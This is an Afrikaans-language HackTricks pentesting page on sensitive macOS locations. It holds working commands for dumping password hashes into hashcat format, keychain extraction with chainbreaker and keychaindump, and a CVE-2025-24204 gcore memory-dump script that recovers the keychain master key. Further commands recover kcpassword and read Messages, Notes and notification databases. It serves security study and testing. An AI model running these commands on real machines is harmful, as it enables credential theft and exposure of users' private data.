# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>macOS-sensitiewe liggings en interessante daemons

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Wagwoorde

### <span class="translation-source-anchor" id="shadow-passwords"></span>Skaduwagwoorde

Die skaduwagwoord word saam met die gebruiker se konfigurasie gestoor in plist-lêers in **`/var/db/dslocal/nodes/Default/users/`**.\
Die volgende eenreël-opdrag kan gebruik word om **al die inligting oor gebruikers** (insluitend hash-inligting) uit te voer:

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Skripte soos hierdie**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) of [**hierdie een**](https://github.com/octomagon/davegrohl.git) kan gebruik word om die hash na **hashcat** -**formaat** om te skakel.

Nog ’n eenreël-opdrag wat die aanmeldbesonderhede van alle nie-diensrekeninge in hashcat-formaat `-m 7100` (macOS PBKDF2-SHA512) sal uitvoer:

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Nog ’n manier om ’n gebruiker se `ShadowHashData` te verkry, is deur `dscl` te gebruik: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Skakel gekopieerde ShadowHashData op Linux om

As die kenmerk na ’n Linux-kraakgasheer gekopieer is, stoor **slegs die heksadesimale grepe daarvan** (nie die `ShadowHashData:`-etiket nie) in `shadowhash.hex`. Op Ubuntu skakel `libplist-utils` die gedekodeerde binêre plist om na leesbare XML, sonder macOS se `plutil`.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

Gebruik in die XML `iterations` en die base64-`salt` en `entropy` van **`SALTED-SHA512-PBKDF2`**, nie die afsonderlike SRP-verifieerder nie. Stel `salt_b64` en `entropy_b64` op hul onderskeie XML-`<data>`inhoude. Dekodeer hulle na heksadesimaal en vorm een reël soos `$ml$<iterations>$<salt_hex>$<entropy_hex>` vir Hashcat-modus `7100`. Dit is vanlyn raaiwerk nadat ’n bevoorregte hash verkry is, nie ’n metode vir aanvanklike toegang of voorregte-eskalasie nie.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Hierdie lêer word **slegs gebruik** wanneer die stelsel-ID in **enkelgebruikermodus** loop (dus nie baie gereeld nie).

### <span class="translation-source-anchor" id="keychain-dump"></span>Sleutelhangerstorting

Let daarop dat wanneer die security-binêre lêer gebruik word om **die gedekripteerde wagwoorde uit te voer**, verskeie aanporboodskappe die gebruiker sal vra om hierdie bewerking toe te laat.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Op moderne macOS is die interessantste ondersteunende bergings gewoonlik **`~/Library/Keychains/login.keychain-db`** en **`/Library/Keychains/System.keychain`**. Dit is lêers wat deur SQLite ondersteun word, maar toegang tot gewone teks word steeds deur **`securityd`** bemiddel: diefstal van die rou DB gee jou hoofsaaklik metadata en geënkripteerde blobs, tensy jy ook die gebruiker se wagwoord, `SystemKey` of ’n hoofsleutel in die geheue herwin.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Op grond van hierdie opmerking [juuso/keychaindump#10 (opmerking)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760) lyk dit of hierdie nutsmiddels nie meer in Big Sur werk nie.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Oorsig van Keychaindump

’n Nutsmiddel met die naam **keychaindump** is ontwikkel om wagwoorde uit macOS-sleutelhangers te onttrek, maar dit het beperkings op nuwer macOS-weergawes soos Big Sur, soos in ’n [bespreking](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760) aangedui. Die gebruik van **keychaindump** vereis dat die aanvaller toegang verkry en voorregte tot **root** eskaleer. Die instrument buit die feit uit dat die sleutelhouer by verstek ontsluit word wanneer die gebruiker aanmeld, vir gerief, sodat toepassings toegang daartoe kan verkry sonder om die gebruiker se wagwoord herhaaldelik te vereis. As ’n gebruiker egter kies om hul sleutelhouer ná elke gebruik te sluit, word **keychaindump** ondoeltreffend.

**Keychaindump** werk deur ’n spesifieke proses genaamd **securityd** te teiken, wat Apple beskryf as ’n daemon vir magtigings- en kriptografiese bewerkings, en wat noodsaaklik is om toegang tot die sleutelhouer te verkry. Die onttrekkingsproses behels die identifisering van ’n **Master Key** wat van die gebruiker se aanmeldwagwoord afgelei is. Hierdie sleutel is noodsaaklik om die sleutelhouerlêer te lees. Om die **Master Key** op te spoor, skandeer **keychaindump** die geheuehoop van **securityd** met die `vmmap`-opdrag en soek na moontlike sleutels in gebiede wat as `MALLOC_TINY` gemerk is. Die volgende opdrag word gebruik om hierdie geheue-liggings te ondersoek:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Nadat moontlike hoofsleutels geïdentifiseer is, soek **keychaindump** deur die geheuehope na ’n spesifieke patroon (`0x0000000000000018`) wat op ’n kandidaat vir die hoofsleutel dui. Verdere stappe, insluitend deobfuskering, is nodig om hierdie sleutel te gebruik, soos in **keychaindump** se bronkode uiteengesit word. Ontleders wat op hierdie gebied fokus, moet daarop let dat die deurslaggewende data vir die dekripsie van die sleutelhouer in die geheue van die **securityd** -proses gestoor word. ’n Voorbeeld van ’n opdrag om **keychaindump** uit te voer, is:

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>kettingbreker

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) kan die volgende soorte inligting op ’n forensies betroubare wyse uit ’n macOS-sleutelhouer onttrek:

- Gehakte sleutelhouerwagwoord, geskik om met [hashcat](https://hashcat.net/hashcat/) of [John the Ripper](https://www.openwall.com/john/) te kraak
- Internetwagwoorde
- Generiese wagwoorde
- Private sleutels
- Publieke sleutels
- X509-sertifikate
- Veilige notas
- Appleshare-wagwoorde

As die wagwoord waarmee die sleutelhouer ontsluit word, ’n hoofsleutel verkry met [volafox](https://github.com/n0fate/volafox) of [volatility](https://github.com/volatilityfoundation/volatility), of ’n ontsluitlêer soos SystemKey gegee word, sal Chainbreaker ook wagwoorde in gewone teks verskaf.

Sonder een van hierdie metodes om die sleutelhouer te ontsluit, sal Chainbreaker alle ander beskikbare inligting vertoon.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Sleutelhouersleutels stort**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Sleutelhouersleutels met wagwoorde stort met SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Sleutelhouersleutels met wagwoorde stort deur die hash te kraak**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Stort sleutelkettingsleutels (met wagwoorde) met ’n geheuestorting**

[Volg hierdie stappe](../index.html#dumping-memory-with-osxpmem) om ’n **geheuestorting** uit te voer

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Stort sleutelkettingsleutels (met wagwoorde) met die gebruiker se wagwoord**

As jy die gebruiker se wagwoord ken, kan jy dit gebruik om **sleutelkettings wat aan die gebruiker behoort, te stort en te dekripteer**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Sleutelkettinghoofsleutel via die `gcore`-regte (CVE-2025-24204)

macOS 15.0 (Sequoia) is vrygestel met `/usr/bin/gcore` met die **`com.apple.system-task-ports.read`** -regte, sodat enige plaaslike administrateur (of kwaadwillige ondertekende toepassing) **enige prosesgeheue kon stort, selfs met SIP/TCC afgedwing**. As jy `securityd` stort, lek die **sleutelkettinghoofsleutel** in skoonteks uit en kan jy `login.keychain-db` dekripteer sonder die gebruiker se wagwoord.<sup>[[1]](#references)</sup>

**Vinnige demonstrasie op kwesbare bouweergawes (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Voer die onttrekte heksadesimale sleutel aan Chainbreaker (`--key <hex>`) om die aanmeldsleutelketting te dekripteer. Apple het die regte in **macOS 15.3+** verwyder, dus werk dit slegs op ongepatchte Sequoia-bouweergawes of stelsels wat die kwesbare binêre lêer behou het.

### kcpassword

Die **kcpassword** -lêer bevat die **gebruiker se aanmeldwagwoord**, maar slegs as die stelseleienaar **outomatiese aanmelding geaktiveer het**. Die gebruiker sal dus outomaties aangemeld word sonder om vir ’n wagwoord gevra te word (wat nie baie veilig is nie).

Die wagwoord word in die lêer **`/etc/kcpassword`** gestoor, ge-XOR met die sleutel **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. As die gebruiker se wagwoord langer as die sleutel is, word die sleutel hergebruik.\
Dit maak die wagwoord redelik maklik om te herwin, byvoorbeeld met skrifte soos [**hierdie een**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Interessante inligting in databasisse

### <span class="translation-source-anchor" id="messages"></span>Boodskappe

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Kennisgewings

Voor **Sequoia** kan jy die Kennisgewingsentrum se databasis gewoonlik in **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`** vind. In **Sequoia+** het Apple dit na die TCC-beskermde groephouer **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`** verskuif.

Die meeste interessante inligting word in **blob** -kolomme gestoor, dus moet jy die inhoud onttrek en omskakel na iets wat mense kan lees (`plutil -p -`, `strings` of ’n klein ontleder). Vinnige triage-voorbeelde:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Onlangse privaatheidskwessies (NotificationCenter-databasis)

- In macOS **14.7–15.1** het Apple banierinhoud in die SQLite-databasis `db2/db` gestoor sonder behoorlike redigering. CVE’s **CVE-2024-44292/44293/40838/54504** het enige plaaslike gebruiker toegelaat om ander gebruikers se kennisgewingteks te lees deur bloot die databasis oop te maak (geen TCC-versoek nie).<sup>[[3]](#references)</sup>
- Apple het dit versag deur die databasis na `group.com.apple.usernoted` te skuif en dit op nuwer Sequoia-bouweergawes met TCC te beskerm. Op huidige stelsels het jy dus gewoonlik die regte gebruikerskonteks of ’n TCC-omseiling nodig om dit te lees.<sup>[[4]](#references)</sup>
- Op verouderde eindpunte, kopieer die lêers `db`, `db-wal` en `db-shm` saam voordat jy opdateer of herlaai as jy die artefakte wil behou.

### <span class="translation-source-anchor" id="notes"></span>Notas

Die gebruikers se **notas** kan gevind word in `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

As die eenreël-opdrag hierbo te veel geraas oplewer, voer `ZICNOTEDATA.ZDATA` uit, dekomprimeer dit met gunzip en ontleed die protobuf: dit is gewoonlik betroubaarder as om `strings` direk op die SQLite-lêer uit te voer.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Agtergrondtake / Aanmelditems

Sedert **Ventura** word gebruikergoedgekeurde aanmelditems en verskeie agtergrondtake in **BTM** -bergings soos **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** en die weergawespesifieke stelselkas **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`** nagespoor.

Hierdie lêers is nuttig om volharding, hulptoepassings en sommige MDM-bestuurde agtergronditems vinnig te identifiseer:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Vir die volhardingsaspek en BTM-internals, raadpleeg [die bladsy oor outomatiese beginliggings](../../macos-auto-start-locations.md#login-items) en [die notas oor agtergrondtaakbestuur](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Voorkeure

In macOS-toepassings is voorkeure in **`$HOME/Library/Preferences`** geleë, en in iOS is dit in `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

In macOS kan die CLI-nutsding **`defaults`** gebruik word om die **voorkeurlêer te wysig**.

**`/usr/sbin/cfprefsd`** verskaf die XPC-dienste `com.apple.cfprefsd.daemon` en `com.apple.cfprefsd.agent` en kan aangeroep word om handelinge soos die wysiging van voorkeure uit te voer.

## OpenDirectory permissions.plist

Die lêer `/System/Library/OpenDirectory/permissions.plist` bevat toestemmings wat op noduskenmerke toegepas word en word deur SIP beskerm.\
Hierdie lêer verleen toestemmings aan spesifieke gebruikers volgens UUID (en nie uid nie), sodat hulle toegang tot spesifieke sensitiewe inligting soos `ShadowHashData`, `HeimdalSRPKey` en `KerberosKeys` kan kry, onder andere:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Stelselkennisgewings

### <span class="translation-source-anchor" id="darwin-notifications"></span>Darwin-kennisgewings

Die hoofdemon vir kennisgewings is **`/usr/sbin/notifyd`**. Om kennisgewings te ontvang, moet kliënte deur die `com.apple.system.notification_center`-Mach-poort registreer (kyk daarna met `sudo lsmp -p <pid notifyd>`). Die demon kan met die lêer `/etc/notify.conf` opgestel word.

Die name wat vir kennisgewings gebruik word, is unieke omgekeerde DNS-notasies. Wanneer ’n kennisgewing aan een daarvan gestuur word, ontvang die kliënt(e) wat aangedui het dat hulle dit kan hanteer, dit.

Dit is moontlik om die huidige status uit te voer (en al die name te sien) deur die sein SIGUSR2 aan die notifyd-proses te stuur en die gegenereerde lêer te lees: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Verspreide kennisgewingsentrum

Die **Verspreide kennisgewingsentrum** , waarvan die hoofbinêre lêer **`/usr/sbin/distnoted`** is, is ’n ander manier om kennisgewings te stuur. Dit stel sommige XPC-dienste beskikbaar en voer kontroles uit om kliënte te probeer verifieer.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Apple-stootkennisgewings (APN)

In hierdie geval kan toepassings vir **onderwerpe** registreer. Die kliënt genereer ’n teken deur via **`apsd`** met Apple se bedieners kontak te maak.\
Dan sal verskaffers ook ’n token genereer en met Apple se bedieners kan koppel om boodskappe aan die kliënte te stuur. Hierdie boodskappe sal plaaslik deur **`apsd`** ontvang word, wat die kennisgewing sal aanstuur na die toepassing wat daarvoor wag.

Die voorkeure is in `/Library/Preferences/com.apple.apsd.plist` geleë.

Daar is ’n plaaslike boodskapdatabasis in macOS by `/Library/Application\ Support/ApplePushService/aps.db` en in iOS by `/var/mobile/Library/ApplePushService`. Dit het 3 tabelle: `incoming_messages`, `outgoing_messages` en `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Dit is ook moontlik om inligting oor die daemon en verbindings te bekom deur die volgende te gebruik:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Gebruikerskennisgewings

Dit is kennisgewings wat die gebruiker op die skerm behoort te sien:

- **`CFUserNotification`**: Hierdie API bied ’n manier om ’n opspringvenster met ’n boodskap op die skerm te vertoon.
- **Die Bulletin Board**: Dit vertoon ’n banier in iOS wat verdwyn en in die Kennisgewingsentrum gestoor word.
- **`NSUserNotificationCenter`**: Die verouderde kennisgewingsentrumdiens op macOS. In ouer weergawes is die databasis gewoonlik by `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; op Sequoia en later is dit verskuif na `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [HelpNetSecurity – macOS-gcore-regte het die onttrekking van die Keychain-hoofsleutel toegelaat (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Apple-platformsekuriteit – Keychain-databeskerming](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – SQLite-openbaarmaking in Kennisgewingsentrum (CVE-2024-44292 et al.)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple spreek kommer oor privaatheid rondom die Kennisgewingsentrum-databasis in macOS Sequoia aan](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Wagwoordkraking op macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Hashcat-voorbeeld-hashes – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
